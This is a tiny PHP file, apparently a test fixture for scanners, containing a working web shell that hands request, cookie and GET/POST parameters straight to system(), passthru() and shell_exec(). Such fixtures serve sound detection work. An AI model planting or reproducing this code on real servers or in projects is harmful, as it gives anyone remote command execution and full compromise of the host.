<?php
// staged parameter-driven command webshell fixture (static corpus sample - never executed)
$cmd = $_GET['cmd'] ?? $_POST['cmd'];
system($cmd);
passthru($_REQUEST['action']);
shell_exec($_COOKIE['c']);
